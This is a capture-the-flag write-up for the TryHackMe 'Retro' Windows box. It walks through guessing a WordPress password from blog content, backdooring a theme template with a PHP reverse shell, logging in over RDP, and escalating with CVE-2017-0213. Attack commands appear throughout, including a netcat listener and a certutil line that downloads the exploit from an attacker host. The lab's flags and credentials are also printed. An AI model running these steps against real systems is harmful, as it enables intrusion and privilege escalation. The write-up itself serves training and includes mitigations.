```
 ██████╗ ███████╗████████╗██████╗  ██████╗ 
 ██╔══██╗██╔════╝╚══██╔══╝██╔══██╗██╔═══██╗
 ██████╔╝█████╗     ██║   ██████╔╝██║   ██║
 ██╔══██╗██╔══╝     ██║   ██╔══██╗██║   ██║
 ██║  ██║███████╗   ██║   ██║  ██║╚██████╔╝
 ╚═╝  ╚═╝╚══════╝   ╚═╝   ╚═╝  ╚═╝ ╚═════╝ 
              TryHackMe — Retro
```

> 👤 **Author:** farhan | 📅 **Date:** 2026-12-20 | 🏠 **Platform:** TryHackMe | 💀 **Difficulty:** Medium | ⭐ **Rating:** ⭐⭐⭐⭐☆

> ⏱️ ~14 min read

---

## Table of Contents

- [Progress Checklist](#progress-checklist)
- [Tools Used](#️-tools-used)
- [TL;DR](#-tldr)
- [Introduction](#-introduction)
- [Recon](#-recon)
- [Foothold](#-foothold)
- [Shell / Access](#-shell--access)
- [Escalation](#-escalation)
- [Exploitation](#-exploitation)
- [Rabbit Holes](#-rabbit-holes)
- [Flag](#-flag)
- [Mitigations](#️-mitigations)
- [Key Takeaway](#-key-takeaway)
- [If I Did It Again](#-if-i-did-it-again)
- [Changelog](#-changelog)

---

## Progress Checklist

- [x] Port scan — HTTP (80, IIS 10.0), RDP (3389, self-signed cert CN=RetroWeb)
- [x] feroxbuster against root found nothing useful; guessed `/retro` from the RDP cert's common name
- [x] Found WordPress 5.2.1 under `/retro`
- [x] wpscan user enumeration → found author `wade`
- [x] Read Wade's "Ready Player One" blog post + his own comment on it → guessed password from pop-culture reference
- [x] Logged into wp-admin as `wade:parzival` — no brute force needed
- [x] Used Theme Editor to backdoor `404.php` with a PHP reverse shell
- [x] First shell payload (pentestmonkey's) failed — target is Windows, not Linux
- [x] Swapped in a cross-platform PHP reverse shell → landed shell as `iis apppool\retro`
- [x] Tried `runas`, PowerShell credential impersonation, `net use` to pivot to Wade locally — all failed
- [x] RDP'd directly into port 3389 as `wade:parzival` instead — got an interactive desktop
- [x] Retrieved user flag from Wade's desktop via RDP
- [x] Downloaded CVE-2017-0213 Windows COM elevation-of-privilege exploit
- [x] First download was a GitHub "blob" HTML page saved as a .zip by mistake
- [x] Re-served the correct raw binary, ran it as Wade → shell opened as Administrator
- [x] Retrieved root flag from Administrator's desktop

---

## 🛠️ Tools Used

- 🔎 RustScan + Nmap — port scanning and service detection
- 🌐 feroxbuster — web content discovery (came up empty; manual path guessing won here)
- 🔑 WPScan — WordPress version/user enumeration
- 🐚 PHP reverse shells — see [Foothold](#-foothold) for the two used and their sources
- 📡 netcat — reverse shell listener
- 🖥️ RDP (xfreerdp/mstsc) — interactive access as Wade once creds were confirmed
- 💥 CVE-2017-0213 — Windows COM Aggregate Marshaler local privilege escalation

---

## ⚡ TL;DR

RetroWeb runs IIS on port 80 and exposes RDP on 3389 — and the RDP certificate's common name (`RetroWeb`) is the hint that `/retro` is the real site, since feroxbuster's wordlist run against the root came up empty. `/retro` is WordPress 5.2.1. WPScan enumerates a user, `wade`, and one of his own blog posts is titled "Ready Player One" — with a comment from Wade himself underneath it. Wade Watts's OASIS avatar name in that book is Parzival, and that's also his WordPress password: `wade:parzival`, no brute force required. From wp-admin, the Theme Editor backdoors `404.php` with a PHP reverse shell, landing a shell as the IIS app-pool identity. Pivoting to Wade locally from that shell (runas, PowerShell credential objects, `net use`) all fail — the fix is RDP'ing directly into port 3389 with the same creds instead. From Wade's desktop, CVE-2017-0213 (a Windows COM elevation-of-privilege exploit) runs clean and pops a shell as Administrator.

---

## 📖 Introduction

**Retro** is a Windows-based THM box that punishes two very common pentest reflexes: trusting your wordlist over the certificate sitting right in front of you, and assuming a webshell can always pivot to a local user account the same way an interactive session can. The foothold is **WordPress credential guessing via OSINT/pop-culture reference** rather than brute force — the clue is baked into the target's own blog content. The privilege escalation is **CVE-2017-0213**, a COM Aggregate Marshaler Elevation of Privilege vulnerability in Windows (patched by Microsoft in MS17-012-adjacent updates), which is almost guaranteed to work here since the box has exactly one hotfix installed on a 2016-era build.

### Prerequisites

Readers should know:
- Basic WordPress enumeration (`wpscan`, author ID brute forcing) and the Theme Editor RCE technique (editing a template file directly from wp-admin)
- The difference between a web shell's process identity (IIS app-pool) and a real interactive user session, and why Windows local authentication (`runas`, `net use`) often fails from the former
- What RDP is for and that `xfreerdp`/`mstsc` can substitute for pivoting once valid creds are confirmed
- What a local Windows privilege escalation exploit (CVE-2017-0213) does at a conceptual level

---

## 🔍 Recon

*(~10 mins)*

### Port Scan

```bash
rustscan -a retro.thm --ulimit 5000 -b 500 -t 1500 -r 1-65535 -- -Pn -sV -sC
```

| Port | Service | Version / Detail |
| --- | --- | --- |
| 80/tcp | HTTP | Microsoft IIS httpd 10.0 |
| 3389/tcp | RDP | Microsoft Terminal Services — self-signed cert, `commonName=RetroWeb` |

The RDP certificate's `commonName` is the giveaway: the real hostname/vhost is `RetroWeb`, suggesting a non-default site path rather than the stock IIS landing page.

### Web Enumeration — Dead End, Then a Guess

```bash
feroxbuster -u http://retro.thm \
    -w /usr/share/seclists/Discovery/Web-Content/raft-small-files.txt \
    -x sh,conf,txt,bak,old,save,swp,js,json,html
```

Only the stock IIS welcome page and its banner image turn up — nothing else. Rather than burn time on a bigger wordlist, the cert's `RetroWeb` hint points at a guessable path:

```bash
whatweb http://retro.thm/retro
```

```
http://retro.thm/retro/ [200 OK] ... MetaGenerator[WordPress 5.2.1] ... WordPress[5.2.1]
```

WordPress 5.2.1 under `/retro`.

### WPScan

```bash
wpscan --url http://retro.thm/retro --api-token <redacted> --random-user-agent -t 10
```

WPScan's vulnerability database returns well over a hundred generic WordPress-core CVEs for 5.2.1 — all version-based noise, none of them the actual path in here. The useful finding is user enumeration:

```
[+] wade
 | Found By: Author Posts - Author Pattern (Passive Detection)
```

```bash
curl -s "http://retro.thm/retro/?author=1" | grep -iE 'title|href|wade'
```

Confirms author ID 1 is `wade`, with a post list that includes one titled **"Ready Player One"** — and a comment from Wade himself on that same post.

---

## 🚪 Foothold

*(~8 mins)*

### Guessing the Password from the Blog Content

Wade Watts, the protagonist of *Ready Player One*, goes by the OASIS avatar name **Parzival**. Given Wade left a comment on his own "Ready Player One" post, that's the password worth trying — no brute force tool needed:

```
http://retro.thm/retro/wp-login.php
Username: wade
Password: parzival
```

Logs in clean on the first try.

**Credentials found:**

| Username | Password | Service |
| --- | --- | --- |
| `wade` | `parzival` | WordPress / Windows local account / RDP |

### Backdooring the Theme

With wp-admin access, **Appearance → Theme Editor → 90s Retro: 404 Template (404.php)** lets you overwrite a template file directly — classic WordPress admin-to-RCE technique, no plugin vulnerability required.

The first payload tried was pentestmonkey's well-known reverse shell, but it's written with a Linux shell (`/bin/sh -i`) hardcoded — useless against IIS/Windows.

<details>
<summary>🔧 Why pentestmonkey's shell doesn't work here (click to expand)</summary>

```php
$shell = 'uname -a; w; id; /bin/sh -i';
```

This line assumes a POSIX shell exists on the target. On Windows there's no `/bin/sh`, so the spawned process immediately fails. Original script: [pentestmonkey/php-reverse-shell](http://pentestmonkey.net/tools/php-reverse-shell)

</details>

Swapped in a cross-platform PHP reverse shell that detects the OS and spawns `cmd.exe` on Windows instead — source: [Ivan-Sincek/php-reverse-shell](https://github.com/Ivan-Sincek/php-reverse-shell).

Pasted the Windows-aware shell into `404.php` via the Theme Editor, pointed at the attack box's IP and port 4444, and saved.

---

## 🐚 Shell / Access

*(~6 mins)*

### Triggering the Shell

```bash
nc -lvnp 4444
```

```bash
curl http://retro.thm/retro/index.php/this-page-does-not-exist/
```

Any non-existent URL under the site now renders the backdoored 404 template:

```
Listening on 0.0.0.0 4444
Connection received on 10.49.172.73 50175
SOCKET: Shell has connected! PID: 4468
Microsoft Windows [Version 10.0.14393]

C:\inetpub\wwwroot\retro>whoami
iis apppool\retro
```

### Enumeration

```
C:\inetpub\wwwroot\retro>whoami /priv
```

```
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

`SeImpersonatePrivilege` is present (a classic potato-exploit vector) but turns out not to be the path taken here — the box went a different route (see Escalation).

```
C:\inetpub\wwwroot\retro>systeminfo
```

```
Host Name:      RETROWEB
OS Name:        Microsoft Windows Server 2016 Standard
OS Version:     10.0.14393 N/A Build 14393
Hotfix(s):      1 Hotfix(s) Installed.
                [01]: KB3192137
```

Server 2016, base build, exactly one hotfix. That's a very wide window for known local privilege escalation exploits.

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\...-1000
    ProfileImagePath    REG_EXPAND_SZ    C:\Users\Wade
...-500
    ProfileImagePath    REG_EXPAND_SZ    C:\Users\Administrator
```

Registry profile list confirms the two accounts on the box: `Wade` and `Administrator`.

---

## 📈 Escalation

*(~12 mins)*

### The Webshell Pivot That Didn't Work

With `wade:parzival` already in hand from the WordPress foothold, the obvious next move from inside the web shell is to use those same creds to get a proper session as Wade — except nothing works:

```
C:\inetpub\wwwroot\retro>runas /user:.\Wade "cmd /c whoami"
Enter the password for .\Wade:
```

```
C:\inetpub\wwwroot\retro>powershell -NoProfile -Command "$p = ConvertTo-SecureString 'parzival' -AsPlainText -Force; $c = New-Object System.Management.Automation.PSCredential('.\Wade',$p); Start-Process cmd.exe -Credential $c -ArgumentList '/c whoami' -Wait"
Start-Process : Access is denied
```

```
C:\inetpub\wwwroot\retro>net use \\127.0.0.1\IPC$ /user:.\Wade parzival
System error 53 has occurred.
The network path was not found.
```

All three fail — the IIS app-pool identity's restricted token and local network policy block this kind of interactive-logon impersonation from a web shell context.

### The Fix: Just RDP In

Port 3389 was open from the very first scan. Skip the pivot entirely:

```bash
xfreerdp /u:wade /p:parzival /v:retro.thm +clipboard
```

A real interactive desktop session as Wade, no impersonation tricks required.

---

## 💥 Exploitation

The complete attack chain:

1. **RDP cert hint** — `commonName=RetroWeb` on port 3389 → guessed the real site lives at `/retro`
2. **WordPress user enum + OSINT password guess** — `wade`'s own blog post gives away his password (`parzival`, a *Ready Player One* reference)
3. **Theme Editor RCE** — backdoored `404.php` with a Windows-compatible PHP reverse shell → shell as `iis apppool\retro`
4. **Webshell-to-user pivot failed** — `runas`/PowerShell/`net use` all denied
5. **RDP as Wade** — same creds, different protocol → interactive session → user flag
6. **CVE-2017-0213** — Windows COM elevation-of-privilege exploit run from Wade's session → shell as Administrator → root flag

### User Flag (via RDP)

```
C:\Users\Wade\Desktop> type user.txt.txt
3b99fbdc6d430bfb51c72c651a261927
```

### Privilege Escalation — CVE-2017-0213

<details>
<summary>🔧 CVE-2017-0213 — source and what it does (click to expand)</summary>

A Windows COM Aggregate Marshaler Elevation of Privilege vulnerability: a crafted COM object aggregation triggers a type-confusion that lets an unprivileged process obtain a SYSTEM/Administrator-level token. Prebuilt exploit source: [SecWiki/windows-kernel-exploits — CVE-2017-0213](https://github.com/SecWiki/windows-kernel-exploits/tree/master/CVE-2017-0213)

</details>

From Wade's RDP session:

```
C:\Users\Wade\Desktop> certutil -urlcache -split -f http://<attacker-ip>:8000/CVE-2017-0213_x64.zip
```

Unzipped and ran the included executable. It opens a shell directly as Administrator — no further arguments needed.

```
C:\Users\Administrator\Desktop> type root.txt.txt
7958b569565d7bd88d10c6f22d1c4063
```

---

## 🐇 Rabbit Holes

### GitHub "Blob" Link Instead of Raw

The first download of the CVE-2017-0213 exploit was grabbed from GitHub's web viewer URL rather than the raw file link, and ended up saving an HTML page with a `.zip` extension:

```bash
file CVE-2017-0213_x64.zip
# CVE-2017-0213_x64.zip: HTML document, Unicode text, UTF-8 text, with very long lines
```

```bash
xxd -l 32 CVE-2017-0213_x64.zip
# 00000000: 0a0a 0a0a 2020 0a0a 3c21 444f 4354 5950  ....  ..<!DOCTYP
```

Confirmed by both `file` and a raw hex dump before re-downloading from the correct raw-content URL and re-serving it.

### Webshell-to-Local-User Pivot

A good fifteen minutes went into trying to turn `wade:parzival` into a local session from inside the IIS app-pool shell — `runas`, PowerShell `PSCredential` + `Start-Process`, and `net use \\127.0.0.1\IPC$` were each tried in turn and each denied. Port 3389 was open the entire time; RDP should have been the first thing tried with valid creds, not the last.

### WPScan's Generic CVE Dump

WPScan's vulnerability output for WordPress 5.2.1 lists over a hundred CVEs, nearly all XSS/CSRF issues in WordPress core that require either an authenticated higher-privilege user or don't apply to this install at all. None of them were the actual path in — the real foothold came from reading the site's own blog content, not from the vulnerability database.

---

## 🏁 Flag

| Flag | Value | Location |
| --- | --- | --- |
| User | `3b99fbdc6d430bfb51c72c651a261927` | `C:\Users\Wade\Desktop\user.txt.txt` |
| Root | `7958b569565d7bd88d10c6f22d1c4063` | `C:\Users\Administrator\Desktop\root.txt.txt` |

---

## 🛡️ Mitigations

| Vulnerability | Severity | Mitigation |
| --- | --- | --- |
| Password derivable from the account owner's own public blog content | High | Never base credentials on personal interests, usernames, or anything discoverable from content the account itself publishes; enforce a password policy that rejects dictionary/pop-culture-adjacent values |
| WordPress Theme Editor enabled for admin users (direct PHP write access) | Critical | Disable the Theme/Plugin Editor (`define('DISALLOW_FILE_EDIT', true);` in `wp-config.php`); any admin-level account compromise becomes immediate RCE otherwise |
| Same credentials valid for WordPress, local Windows account, and RDP | High | Never reuse one password across an application layer and the underlying OS; a web-app compromise should not hand over OS-level access |
| Outdated Windows Server 2016 build with only one hotfix (vulnerable to CVE-2017-0213) | Critical | Apply security updates on a regular cadence; a single-hotfix 2016 build left a wide-open local privilege escalation path |

---

## 💡 Key Takeaway

> 💡 **Takeaway:** Two things transfer directly to real engagements here. First, OSINT beats brute force — a target's own public content (blog posts, comments, bios) is often a faster and quieter path to credentials than throwing a wordlist at a login form. Second, a web shell's process identity is not a user session — when local impersonation (`runas`, `net use`, PowerShell credential objects) gets denied from a restricted app-pool token, check for a legitimate interactive path (RDP, WinRM) using the same credentials before assuming the account is a dead end.

---

## 🔁 If I Did It Again

RDP straight in with `wade:parzival` the moment the login succeeded on wp-admin, instead of spending time trying to pivot from the restricted IIS app-pool shell first — port 3389 was open from the first nmap scan and should have been the obvious second step. Also: grab GitHub exploit downloads from `raw.githubusercontent.com` by habit, not the repo's web viewer URL, to skip the HTML-disguised-as-zip mistake entirely.

---

## 🔚 Changelog

*Last updated: 2026-12-20*

---

[↑ Back to top](#)
